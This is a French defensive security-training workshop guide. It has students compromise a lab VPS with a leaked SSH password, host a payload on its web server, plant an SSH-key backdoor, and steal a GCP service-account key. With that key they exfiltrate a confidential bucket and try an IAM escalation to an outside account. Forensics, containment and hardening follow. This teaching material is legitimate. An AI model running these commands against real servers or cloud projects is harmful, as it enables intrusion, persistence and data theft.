# Atelier 05 — Cloud Hijacking : VPS compromis → prise de contrôle GCP (~3h)

> ⚠️ **Cadre pédagogique défensif.** On apprend à se protéger. Cibles **uniques
> et autorisées** : le VPS de lab `109.199.97.174` et le projet cloud de lab
> `soluvia-cloud-lab` (propriété du formateur). On ne touche à rien d'autre — en
> particulier **jamais** l'IP de prod IONOS `212.227.54.146`.
>
> 👉 Ce guide n'est **pas** une notice à suivre les yeux fermés. Tu reçois une
> **mission**, des **indices**, et — repliées — les **commandes exactes**. À toi
> de choisir combien tu t'appuies dessus (voir « Choisis ta piste »).

---

## 🚦 Pré-vol (2 min)

- [ ] Depuis le **dossier de la formation**, `bash scripts/check_atelier_ready.sh 05`
      affiche **« Tout est prêt »**.
- [ ] J'ai lu `ELEVE-1-avant-latelier.md` (le contexte Soluvia, le vocabulaire).
- [ ] J'ai `gcloud` installé **sur ma VM Linux** (`gcloud version` répond). Sinon,
      installe-le (dépôt officiel Google) :
      ```bash
      sudo apt-get update && sudo apt-get install -y apt-transport-https ca-certificates gnupg curl
      curl https://packages.cloud.google.com/apt/doc/apt-key.gpg | sudo gpg --dearmor -o /usr/share/keyrings/cloud.google.gpg
      echo "deb [signed-by=/usr/share/keyrings/cloud.google.gpg] https://packages.cloud.google.com/apt cloud-sdk main" | sudo tee /etc/apt/sources.list.d/google-cloud-sdk.list
      sudo apt-get update && sudo apt-get install -y google-cloud-cli
      ```
      (alternative rapide : `sudo snap install google-cloud-cli --classic`).
- [ ] J'ai reçu de Yohann la **fiche de credentials** (compte SSH + mot de passe).

> 🖥️ **Où taper les commandes ?** Ouvre ton Terminal **dans le dossier de cet
> atelier** (`lab/atelier-05-cloud-hijacking-lab/`) et lances-y ton copilote
> (`claude`) — c'est ce qui active le garde-fou anti-spoiler. Les commandes
> `bugs/…` et `checkpoints/…` sont **locales à ce dossier**. Certaines commandes
> se tapent **sur ta VM Linux**, d'autres **dans le serveur** (une fois connectée
> en SSH) : le guide précise à chaque fois.

---

## 🎯 La mission

Une entreprise fictive, **Soluvia SAS**, a vu deux de ses clés secrètes fuiter
par erreur sur un dépôt de code public. Tu joues l'attaquant éthique : tu as
récupéré ces clés et tu dois **démontrer l'impact maximal** du leak.

**Tu as 3 preuves à rapporter** (ce sont tes livrables) :

1. **Preuve #1 — Héberger un « payload »** : montrer qu'un fichier que tu déposes
   sur le serveur de Soluvia est **téléchargeable publiquement** depuis Internet.
2. **Preuve #2 — Exfiltrer le coffre cloud** : télécharger au moins un fichier
   depuis le bucket confidentiel GCP de Soluvia.
3. **Preuve #3 — Le fichier le plus sensible** : trouver dans le bucket le
   fichier « jackpot » (un fichier de sauvegarde d'identifiants) et afficher son
   contenu.

> 🔒 Le mot de passe SSH, le contenu du fichier jackpot et l'IP de l'attaquant
> (pour la partie enquête) sont **ta preuve à conquérir** : ils ne sont écrits
> nulle part dans ce guide. Quand tu les as, montre-les à Yohann.

**Critère de réussite** : un fichier à toi servi en HTTP 200 depuis l'IP de
Soluvia **et** un fichier confidentiel téléchargé depuis le bucket cloud.
**Budget temps** : ~45 min VPS, ~45 min GCP, ~60 min défense/forensic, ~30 min audit IA.

---

## 🚧 Périmètre de cet atelier

- ✅ **Dans le scope** : connexion SSH avec credential leakué, reconnaissance du
  VPS, héberger un payload via le serveur web (Caddy), observer la persistence (cron, service,
  `authorized_keys`), pivoter vers GCP avec la clé de service account, énumérer
  l'IAM, exfiltrer un bucket, tenter une escalade IAM, puis **forensic**
  (`auth.log` + Cloud Audit Logs), **containment** et **durcissement**.
- ❌ **Hors scope** (d'autres ateliers) : vol de cookie côté navigateur,
  infostealer, mobile, OAuth, ransomware… Si tu pars là-dessus, ton copilote te
  recentrera.
- 🛡️ **Garde-fou actif** : le dossier `.claude/` de cet atelier empêche ton
  copilote de te souffler la solution **et** refuse toute cible hors lab (dont
  l'IP de prod). **Ne le désactive pas** — c'est ce qui rend l'apprentissage réel.

---

## 🔍 vs 🧭 — Choisis ta piste (au début, et tu peux changer)

| | 🔍 **Autonome (découverte)** | 🧭 **Assisté (guidé)** |
|---|---|---|
| Pour qui | Tu veux chercher par toi-même | Tu débutes / tu veux avancer pas à pas |
| Les commandes | **N'ouvre pas** les blocs « 👉 Montre-moi la commande » | Ouvre-les et suis-les, chacune est expliquée |
| Ton copilote | Te pose des questions, ne donne pas la réponse | T'explique chaque étape |
| La règle | Essaie 10 min avant de déplier | Après chaque étape : **explique en 1 phrase ce que tu viens de faire** |

> Quelle que soit ta piste, à chaque ✋ Checkpoint tu dois pouvoir **expliquer**
> ce que tu as fait. Copier sans comprendre, c'est exactement ce que les
> attaques exploitent.

---

## 🧠 Carnet de bord (les mots qu'on va croiser)

| Mot | En clair | Image |
|---|---|---|
| **Credential leak** | Une clé exposée par erreur | Une clé d'appart oubliée sous le paillasson, photographiée par un passant |
| **SSH** | Se connecter au serveur à distance, en terminal | Avoir les clés et entrer dans l'appartement |
| **Caddy** | Le serveur web qui sert le port 80 du VPS | La vitrine du magasin, visible de la rue |
| **Payload** | Un fichier déposé par l'attaquant, téléchargeable | Coller son affiche sur la vitrine officielle de Soluvia |
| **Service account / clé JSON** | Un « compte machine » + son fichier-clé, sans MFA | Un badge magnétique universel : qui l'a, entre |
| **Bucket** | Un grand dossier de stockage cloud | Le coffre où Soluvia range ses fichiers RH |
| **IAM** | Qui a le droit de faire quoi dans le cloud | Le trousseau de droits accroché au badge |
| **Persistence** | Rester après coup (clé en plus, cron, service) | Se faire un double des clés avant de partir |
| **Exfiltration** | Copier les données chez soi | Sortir les dossiers du coffre dans son sac |
| **Audit Logs** | Le journal des actions cloud | Les caméras de surveillance — utiles *si* allumées |
| **IOC** | Une trace qui trahit l'intrusion | Une porte forcée, un badge utilisé à 3h du matin |

---

# 🔴 LE CŒUR — l'attaque (≈90 min, 2 tracks)

> Objectif global : passer de « j'ai juste deux clés » à « je suis dans le
> serveur ET j'ai vidé le coffre cloud ». Track A ouvre Track B (la clé du cloud
> est sur le serveur).

## TRACK A — Le VPS compromis (≈45 min)

### Étape 1 — Connexion et reconnaissance (10 min)

**Objectif** : entrer dans le serveur avec le credential leakué, puis comprendre
« qui suis-je, qu'est-ce qui tourne ici ? ».

**Indice (Autonome)** : tu as un compte (`lab-red`) et un mot de passe (sur ta
fiche). Une fois entrée, un serveur n'est jamais « juste un site » : qui d'autre
a un compte ? quels services écoutent ? qu'est-ce que le site web expose ?

<details><summary>👉 Montre-moi les commandes</summary>

**1. Se connecter** (le mot de passe est sur ta fiche de credentials) :

```bash
ssh lab-red@109.199.97.174
```

> 💡 Si SSH râle avec « host key verification failed », ajoute
> `-o StrictHostKeyChecking=no` (acceptable car c'est *notre* lab).

**2. Qui suis-je et où suis-je ?**

```bash
id && whoami && hostname
uname -a
```

**3. Qui d'autre a un vrai shell ?** (un attaquant cherche d'autres cibles)

```bash
cat /etc/passwd | grep -v nologin | grep -v false
```

**4. Quels ports/services écoutent ?**

```bash
ss -tlnp
```

> 💡 Ce VPS héberge **plein d'autres ateliers** : tu vas voir beaucoup de ports
> (3001-3010, 4000, 5000, 6060-6067, 7080, 8080…). C'est **normal**. Pour cet
> atelier, concentre-toi sur le **22** (SSH) et le **80** (le web public, servi
> par **Caddy**).

**5. Qu'est-ce que le serveur web sert au public ?**

```bash
ls -la /var/www/html/
```

Tu verras des dossiers intéressants : `payloads/`, `soluvia-secure/`, `c2/`.

**6. Le moment-clé : la tâche planifiée cachée**

```bash
crontab -l
```

Repère une ligne du genre `*/5 * * * * curl ... /c2/beacon.php ...` : c'est un
**beacon C2** qui « téléphone à la maison » toutes les 5 minutes.

</details>

✋ **Mini-checkpoint** : tu sais dire (a) quel compte tu utilises, (b) ce que
le serveur web expose, (c) ce que fait le cron beacon ? Si oui, continue.

---

### Étape 2 — Héberger ton payload via le serveur web (15 min) — **PREUVE #1**

**Objectif** : déposer un fichier à toi dans le dossier servi par le serveur web
(Caddy), et vérifier que **n'importe qui sur Internet** peut le télécharger depuis
l'IP de Soluvia.

**Indice (Autonome)** : le serveur web sert le contenu d'un dossier précis (tu l'as
vu à l'étape 1). Si tu y déposes un fichier, à quelle URL devient-il accessible ?
Comment vérifier depuis ta VM, sans être dans le serveur ?

<details><summary>👉 Montre-moi les commandes</summary>

**1. Regarder le payload déjà en place** (installé par le formateur) :

```bash
ls -la /var/www/html/payloads/
cat /var/www/html/payloads/dropper.sh
```

**2. Créer ton propre payload** (un script bash inoffensif, symbolique) :

```bash
cat > /tmp/my-payload.sh << 'EOF'
#!/bin/bash
# Simulation payload attaquant — lab IACS #5 (inoffensif)
echo "[payload] VPS Soluvia compromis : $(hostname) — $(date)"
echo "[payload] Utilisateur : $(whoami) — IP locale : $(hostname -I)"
EOF
```

**3. Le copier dans le dossier servi par le serveur web et le rendre lisible**
(le dossier `/payloads/` t'appartient — compte `lab-red` — donc le `cp` passe) :

```bash
cp /tmp/my-payload.sh /var/www/html/payloads/my-payload-$(whoami).sh
chmod 644 /var/www/html/payloads/my-payload-$(whoami).sh
```

**4. Vérifier l'accessibilité publique** — d'abord depuis le serveur :

```bash
curl -s http://109.199.97.174/payloads/my-payload-$(whoami).sh
```

**5. Puis depuis ta VM** (ouvre un AUTRE terminal, pas dans le SSH) :

```bash
curl -I http://109.199.97.174/payloads/my-payload-lab-red.sh
```

`HTTP/1.1 200 OK` = ton fichier est téléchargeable par le monde entier depuis
l'IP « officielle » de Soluvia. **C'est ta Preuve #1.** Fais aussi une capture
du navigateur sur `http://109.199.97.174/payloads/`.

</details>

> 💬 **Pourquoi c'est grave** : un email de phishing dont le lien pointe vers
> l'IP *réputée propre* de Soluvia passe plus facilement les filtres anti-spam
> qu'un VPS anonyme. Le serveur compromis devient un CDN à malwares crédible.

---

### Étape 3 — Observer la persistence + poser ta backdoor SSH (10 min)

**Objectif** : comprendre ce qui est fait pour **survivre** à un changement de
mot de passe, et ajouter ta propre porte dérobée.

**Indice (Autonome)** : sur Linux, deux mécanismes classiques font « rester » un
attaquant : les tâches planifiées (cron) et les services système (systemd). Et
une 3ᵉ porte : ta **clé SSH publique** ajoutée aux clés autorisées du compte.

<details><summary>👉 Montre-moi les commandes</summary>

**1. Observer le faux service systemd** :

```bash
systemctl status sys-updater
systemctl cat sys-updater     # voir la ligne ExecStart : ce qu'il exécute vraiment
```

**2. Reconfirmer le cron beacon** :

```bash
crontab -l | grep beacon
```

**3. Ajouter ta propre backdoor SSH** (clé publique). D'abord, sur **ta VM**,
récupère ta clé publique (ou génère-en une) :

```bash
cat ~/.ssh/id_ed25519.pub 2>/dev/null || ssh-keygen -t ed25519
```

Puis, **dans le serveur** (session SSH), ajoute-la aux clés autorisées :

```bash
mkdir -p ~/.ssh && chmod 700 ~/.ssh
touch ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys
echo "COLLE_ICI_TA_CLE_PUBLIQUE" >> ~/.ssh/authorized_keys
cat ~/.ssh/authorized_keys
```

</details>

> 💬 **Le piège défensif** : si Soluvia détecte le leak et change le mot de passe
> de `lab-red`, ça **n'enlève pas** ta clé d'`authorized_keys`. Tu gardes l'accès.
> C'est pourquoi la réponse à incident doit **purger** ce fichier.

---

### Étape 4 — Repérer la clé du cloud (le pivot) (5 min)

**Objectif** : trouver, sur le serveur, la clé qui ouvre le coffre cloud GCP.

**Indice (Autonome)** : `gcloud` range sa configuration et ses clés dans un
dossier caché du home (`.config/gcloud/`). Cherche un fichier `.json` de type
« service account ».

<details><summary>👉 Montre-moi les commandes</summary>

```bash
ls -la /home/lab-red/.config/gcloud/
cat /home/lab-red/.config/gcloud/service-account.json | head -5
```

Les premières lignes montrent `"type": "service_account"` et
`"project_id": "soluvia-cloud-lab"`. **Cette clé EST une identité GCP.**

</details>

✋ **Checkpoint 1** — réponds (à voix haute ou par écrit) :
- Par quoi es-tu entrée, et qu'est-ce que ça t'a donné ?
- Cite les **3 mécanismes de persistence** observés (service / cron / clé SSH).
- Pourquoi une connexion SSH avec un credential leakué passe-t-elle « sous les radars » ?

> Pour te tester en QCM : `bash checkpoints/check_1.sh`

---

## TRACK B — La prise de contrôle GCP (≈45 min)

### Étape 5 — Copier la clé et activer l'identité GCP (10 min)

**Objectif** : récupérer la clé JSON sur ta VM et t'authentifier auprès de
Google Cloud avec — sans aucun mot de passe ni MFA.

**Indice (Autonome)** : tu peux copier un fichier depuis le serveur avec `scp`.
Ensuite, `gcloud auth activate-service-account` accepte un fichier-clé. Comment
vérifies-tu, après, **quelle identité** est active ?

<details><summary>👉 Montre-moi les commandes</summary>

**1. Copier la clé depuis le VPS vers ta VM** (à taper **sur ta VM**) :

```bash
scp lab-red@109.199.97.174:/home/lab-red/.config/gcloud/service-account.json /tmp/lab-red-key.json
```

> 💡 Si `scp` est bloqué, replie sur :
> `ssh lab-red@109.199.97.174 'cat /home/lab-red/.config/gcloud/service-account.json' > /tmp/lab-red-key.json`

**2. Activer l'identité et fixer le projet** :

```bash
gcloud auth activate-service-account --key-file=/tmp/lab-red-key.json
gcloud config set project soluvia-cloud-lab
```

**3. Vérifier qui tu es maintenant aux yeux de GCP** :

```bash
gcloud config get-value account
gcloud config list
```

Tu dois voir le compte `lab-red@soluvia-cloud-lab.iam.gserviceaccount.com`.

</details>

> 💬 **À retenir** : aucun email envoyé à Romain, aucune notification, aucun SMS.
> La clé = l'identité. C'est la force *et* la faiblesse des service accounts.

---

### Étape 6 — Énumérer droits et ressources (10 min)

**Objectif** : cartographier ce que ce compte peut faire (l'équivalent cloud de
la reconnaissance).

**Indice (Autonome)** : avec `gcloud`, tu peux demander la « politique IAM » du
projet (qui a quel rôle), lister les buckets, lister les VM. Quel rôle a `lab-red` ?

<details><summary>👉 Montre-moi les commandes</summary>

```bash
# Quels droits IAM sur le projet ?
gcloud projects get-iam-policy soluvia-cloud-lab

# Quels buckets de stockage existent ?
gcloud storage buckets list

# Y a-t-il des VM Compute Engine ? (souvent vide en free tier)
gcloud compute instances list 2>/dev/null

# Quels autres comptes de service existent ?
gcloud iam service-accounts list
```

Observe le **rôle** attaché à `lab-red` dans la politique IAM : c'est lui qui
détermine ce que tu peux faire (lire seulement ? écrire ? tout supprimer ?).

</details>

> 💬 **Question-clé** : ce rôle est-il le **minimum nécessaire** (lecture d'un
> bucket) ou un « droit au cas où » bien trop large ? Garde la réponse pour la
> défense.

---

### Étape 7 — Exfiltrer le bucket confidentiel (15 min) — **PREUVES #2 et #3**

**Objectif** : lister puis télécharger les fichiers confidentiels, et afficher le
fichier « jackpot ».

**Indice (Autonome)** : `gcloud storage ls` liste un bucket, `gcloud storage cp`
copie. Un fichier porte un nom qui sent la sauvegarde d'identifiants…

<details><summary>👉 Montre-moi les commandes</summary>

**1. Lister le contenu du bucket confidentiel** :

```bash
gcloud storage ls gs://soluvia-cloud-lab-confidentiel/
gcloud storage ls -l gs://soluvia-cloud-lab-confidentiel/   # tailles + dates
```

**2. Tout télécharger en local (exfiltration)** — **Preuve #2** :

```bash
mkdir -p /tmp/exfil-soluvia
gcloud storage cp -r gs://soluvia-cloud-lab-confidentiel/ /tmp/exfil-soluvia/
ls -la /tmp/exfil-soluvia/soluvia-cloud-lab-confidentiel/
```

**3. Afficher le fichier le plus sensible** — **Preuve #3** :

```bash
cat /tmp/exfil-soluvia/soluvia-cloud-lab-confidentiel/backup-credentials.txt
```

Ce fichier (fictif) contient des identifiants de tout le SI de Soluvia. **C'est
le jackpot — ta Preuve #3.** Ne le recopie pas ici : montre-le à Yohann.

</details>

> 💬 **Pourquoi c'est le moment « aha »** : en 30 secondes, avec un fichier de 2 Ko,
> tu as les salaires de 87 personnes et les mots de passe de tout le SI — depuis
> n'importe où dans le monde. Et sans Audit Logs activés, **aucune trace**.

---

### Étape 8 — Tenter la persistence IAM (10 min) — bonus

**Objectif** : voir la différence entre un accès *temporaire* (la clé) et un
accès *permanent* (un droit IAM ajouté à ton propre compte).

**Indice (Autonome)** : `gcloud projects add-iam-policy-binding` ajoute un rôle à
un membre. Réussit-il ? La réponse t'apprend si le moindre privilège a été
respecté.

<details><summary>👉 Montre-moi la commande</summary>

```bash
# Adresse FICTIVE de lab — ne jamais utiliser une vraie adresse externe
gcloud projects add-iam-policy-binding soluvia-cloud-lab \
  --member="user:attacker-test-iacs-lab@gmail.com" \
  --role="roles/editor" 2>&1
```

**Deux issues possibles, toutes deux instructives** :
- **Succès** → même si Soluvia révoque la clé, ton compte garde `roles/editor` :
  la compromission est **permanente** jusqu'à un audit IAM complet.
- **Échec `PERMISSION_DENIED`** → leçon de **moindre privilège** : le compte peut
  lire/écrire le stockage, mais pas s'ajouter des droits. La défense a tenu *là*.

</details>

✋ **Checkpoint 2** — Tu as tes **3 preuves** ? Tu sais expliquer **pourquoi** tu
n'as eu besoin d'aucun mot de passe pour entrer dans le cloud (la clé = l'identité) ?

---

## 🔬 Fais varier un paramètre (5 min) — sens l'effet d'UN réglage

Avant de défendre, regarde l'effet d'un seul réglage :

- **Le rôle IAM** : si `lab-red` n'avait eu que `roles/storage.objectViewer` sur
  **un seul** bucket (au lieu d'un rôle large), qu'est-ce que tu n'aurais **pas**
  pu faire ? (Réponse : ni écrire, ni supprimer, ni toucher aux autres buckets.)
- **Les Audit Logs** : note s'ils étaient activés. À l'étape forensic, on
  cherchera la trace de ton `gcloud storage cp`. Sans logs activés → invisible.

➡️ Conclusion à écrire en 1 ligne : *« le réglage qui aurait le plus limité les
dégâts aurait été ___ parce que ___. »*

---

## 🐛 Casse-moi la défense — Bug Hunt (15 min)

On te donne une **config de sécurité cloud déjà écrite… mais cassée**. Ton job :
trouver le défaut, **modifier le fichier** pour le corriger, et relancer le test
jusqu'au vert (= le scénario rejoué serait bloqué ou détecté).

```bash
# 1. Lance le test : il pointe ce qui ne va pas dans la config
bash bugs/test_v1.sh

# 2. Ouvre le fichier de config, corrige la (ou les) valeur(s) fautive(s)
nano bugs/v1-defense.js   # ou: code bugs/v1-defense.js

# 3. Relance le test : il doit afficher ✅ PASS
bash bugs/test_v1.sh
```

→ Le test passe au vert **seulement** quand ta correction neutralise réellement
le scénario. L'explication est dans `bugs/v1_explication.md` (à lire **après**
avoir cherché). Il y a 3 configs cassées : `v1` (facile), `v2` (moyen), `v3`
(subtile — sur la détection, pas seulement le blocage).

Les réglages couverts : secrets en clair (`plaintextCreds`), moindre privilège
(`leastPrivilege`), MFA console (`mfaOnConsole`), rotation des clés
(`keyRotation`), journaux (`auditLogs`), alerte changement IAM (`iamChangeAlert`).

---

# 🔵 LA DÉFENSE — réponse à incident + durcissement (≈60 min)

> On change de chapeau : tu es maintenant l'équipe sécurité de Soluvia, appelée
> en urgence. L'attaque a déjà eu lieu. Méthode : **comprendre** (forensic),
> **stopper** (containment), **durcir** (pour que ça ne recommence pas).

### Défense 1 — Forensic VPS : trouver QUI est entré

Le piège du débutant : classer les IP par nombre de tentatives. Sur un serveur
public, ce classement ne montre que les **bots** les plus bavards. La bonne
question n'est pas « qui a le plus essayé ? » mais « qui a **réussi** ? ».

> 💡 Pas besoin de root : `auth.log` et l'access-log Caddy sont **lisibles** par
> ton compte `lab-red`. Reste connectée en `ssh lab-red@109.199.97.174`.

```bash
ssh lab-red@109.199.97.174

# Le bruit de fond (énorme, inutile pour désigner l'attaquant)
grep "Failed password" /var/log/auth.log | wc -l

# LA ligne qui compte : qui est entré ?
grep "Accepted password" /var/log/auth.log
#   → note l'heure et l'IP du champ "from" : c'est NOTRE attaquant

# Dérouler toute l'activité de cette IP (remplace par celle trouvée)
IP="<IP_ATTAQUANT>"
grep "$IP" /var/log/auth.log | tail -8     # brute force → succès → reconnexion persistence
```

**Re-vérifie** ensuite les artefacts : `systemctl status sys-updater`,
`crontab -u lab-red -l`, `cat /home/lab-red/.ssh/authorized_keys`,
`grep "beacon.php" /var/log/caddy/access.log`.

### Défense 2 — Forensic GCP : suivre l'exfiltration (Cloud Audit Logs)

```bash
gcloud logging read \
  'protoPayload.authenticationInfo.principalEmail="lab-red@soluvia-cloud-lab.iam.gserviceaccount.com"' \
  --project=soluvia-cloud-lab --limit=50 --format=json > /tmp/gcp-audit.json
```

Cherche les méthodes `storage.objects.list` (il a « regardé dans le coffre ») et
`storage.objects.get` (il a pris les fichiers). Et `SetIamPolicy` (a-t-il tenté
une escalade ?). *Si le journal est vide* → les Data Access Logs n'étaient pas
activés : leçon majeure (voir Bug Hunt v3).

### Défense 3 — Containment (l'ordre compte : bloquer avant d'effacer les preuves)

> 🔑 **Qui fait quoi ?** Les actions qui touchent le pare-feu et les services
> système exigent **root** : Yohann les joue (ou te prête un shell root pour la
> démo). Toi (compte `lab-red`), tu peux déjà purger **tes propres** artefacts
> (ta backdoor SSH, ta cron, ton payload). On distingue les deux ci-dessous.

```bash
# --- Côté root (Yohann) : bloquer l'IP, couper la persistence système ---
ufw deny from <IP_ATTAQUANT> to any && ufw enable && ufw status
systemctl stop sys-updater && systemctl disable sys-updater

# --- Côté lab-red (toi) : retirer TES artefacts ---
sed -i '/participant-backdoor/d' /home/lab-red/.ssh/authorized_keys
crontab -u lab-red -r
rm /var/www/html/payloads/my-payload-*.sh     # garder dropper.sh = preuve

# GCP — désactiver la clé compromise (remplace KEY_ID)
gcloud iam service-accounts keys list \
  --iam-account=lab-red@soluvia-cloud-lab.iam.gserviceaccount.com --project=soluvia-cloud-lab
gcloud iam service-accounts keys disable <KEY_ID> \
  --iam-account=lab-red@soluvia-cloud-lab.iam.gserviceaccount.com --project=soluvia-cloud-lab
```

### Défense 4 — Durcir pour l'avenir (les 6 réglages du Bug Hunt)

| Réglage | Menace bloquée / détectée |
|---|---|
| **Pas de secret en clair** (Secret Manager + hook pre-commit) | Le leak lui-même (cause racine) |
| **Moindre privilège** (`objectViewer` ≠ `admin`) | Écriture/suppression/buckets non concernés |
| **MFA sur la console** | Compromission d'un compte humain |
| **Rotation des clés** | Une clé leakuée exploitable indéfiniment |
| **Audit Logs (Data Access)** | Rend l'exfiltration **visible** |
| **Alerte sur `SetIamPolicy`** | Détecte une escalade IAM en temps réel |

> 💡 Les 3 alertes (changement IAM, téléchargements en masse, création de clé)
> coûtent **0 €** et auraient détecté l'attaque en temps réel.

---

# 🔍 L'AUDIT — repérer les traces (≈30 min)

Si tu gérais Soluvia, **comment verrais-tu que tu as été visitée ?**

```bash
# 1. Une connexion SSH RÉUSSIE inattendue (l'IOC central)
grep "Accepted password" /var/log/auth.log

# 2. Des artefacts de persistence
systemctl status sys-updater ; crontab -u lab-red -l ; cat /home/lab-red/.ssh/authorized_keys

# 3. Le VPS utilisé comme relai (beacon régulier dans l'access-log Caddy)
grep "beacon.php" /var/log/caddy/access.log | head
```

**Les 3 IOC à reconnaître** :
1. une connexion SSH **réussie** depuis une IP inconnue (≠ rafale de bots) ;
2. un service/cron/clé SSH que personne n'a légitimement installé ;
3. un pattern régulier (toutes les 5 min) vers une URL `/c2/` = beacon automatisé.

**Côté cloud** : une rafale de `storage.objects.get` par un service account = une
exfiltration ; un `SetIamPolicy` non planifié = une tentative d'escalade.

**Les 3 réflexes de réaction** : révoquer la clé/le compte concerné, **auditer
l'IAM** (pas seulement faire tourner la clé), purger les artefacts de persistence.

### 🤖 Forensic IA — fais rédiger (puis CRITIQUE) un rapport d'incident

Un analyste presse-bouton demanderait à une IA d'écrire le rapport. Fais-le —
**mais ton vrai travail est de repérer ce que l'IA invente** (hallucinations).

```bash
# 1) Sur le VPS (lab-red), exporte tous les IOC dans un fichier
bash scripts/ioc-export.sh > /tmp/ioc-export.txt

# 2) Envoie-le au Forensic-IA du lab (depuis ta VM, AUCUNE clé requise)
curl -s https://forensic-ia.109-199-97-174.sslip.io/forensic \
  -H 'Content-Type: application/json' \
  --data-binary "$(python3 -c 'import json;print(json.dumps({"ioc":open("/tmp/ioc-export.txt").read()}))')" \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["rapport"])'
```

> 🔎 Compare le rapport aux IOC réels : une IP inventée ? un horaire faux ? une
> méthode GCP jamais vue dans les logs ? **C'est ça, l'audit IA** : ne jamais
> signer un rapport qu'on n'a pas vérifié. (Tu peux aussi ouvrir
> <https://forensic-ia.109-199-97-174.sslip.io> dans le navigateur.)

## 📊 Mesure-toi (auto-évaluation, sans note)

| Mesure | Ton résultat |
|---|---|
| Temps « 2 clés » → shell sur le VPS | ___ min |
| Temps shell → fichiers exfiltrés du bucket | ___ min |
| Preuves obtenues (payload public / exfil / jackpot) | ___ / 3 |
| Après la défense : le scénario rejoué est **bloqué ou détecté** ? | Oui / Non |
| IOC que tu saurais repérer en audit | ___ / 3 |

✋ **Checkpoint final** — Tu sais : (a) refaire la chaîne VPS→GCP, (b) citer 3
défenses et ce qu'elles bloquent/détectent, (c) nommer 3 traces d'audit ?
- Teste-toi : `bash checkpoints/check_final.sh` (et, si tu veux, le « juge IA » :
  `checkpoints/llm-judge.md`).
- Score ≥ 80 % → file au 🏆 **Bonus**. Score < 60 % → fais le ⚡ **Sprint**.

---

## ⚡ SPRINT (si tu es en retard / pas sûre, 30 min)

Refais **seulement** le minimum, en 🧭 Assisté :
1. SSH `lab-red` → 2. dépose 1 payload (Preuve #1) → 3. récupère la clé JSON →
4. active gcloud → 5. `gcloud storage cp` du bucket (Preuve #2 + #3).
6. Applique **une seule** défense (la rotation de clé OU le moindre privilège) et
   explique ce qu'elle aurait changé. Objectif : **une** boucle attaque → défense.

## 🏆 BONUS (si tu es à l'aise, 60 min)

- **Défi 1** — Lis `grille-salaires-2026.csv` : combien de salariés ? quel salaire
  fictif le plus élevé ?
- **Défi 2** — Tente l'escalade IAM (Étape 8). Réussie ou refusée, explique en 3
  phrases pourquoi révoquer une clé ne suffit pas toujours.
- **Défi 3 (Bug Hunt avancé)** — Répare `bugs/v3-defense.js` (le plus subtil) et
  explique pourquoi des accès parfaitement verrouillés ne suffisent pas sans
  **détection**.

---

## 🎓 Wrap-up (10 min) — ton livrable

Remplis et garde ceci :

- [ ] **Preuve #1** : URL de ton payload (HTTP 200) + capture du navigateur.
- [ ] **Preuve #2** : capture du listing du bucket + du dossier local exfiltré.
- [ ] **Preuve #3** : le fichier jackpot affiché (montré à Yohann, pas recopié ici).
- [ ] Capture : la timeline forensic (`Accepted password` + l'IP) après la défense.
- [ ] Capture : après containment, la clé JSON GCP **désactivée**.
- [ ] **Ce que je retiens en 3 lignes** (pour la prochaine fois).

> Question pour réfléchir (pas de bonne réponse) : *si tu gérais le cloud d'une
> PME et ne pouvais activer que **deux** des défenses vues aujourd'hui, lesquelles
> et pourquoi ?*

➡️ Quand c'est fait, ouvre `ELEVE-3-debrief.md` pour clore l'atelier.
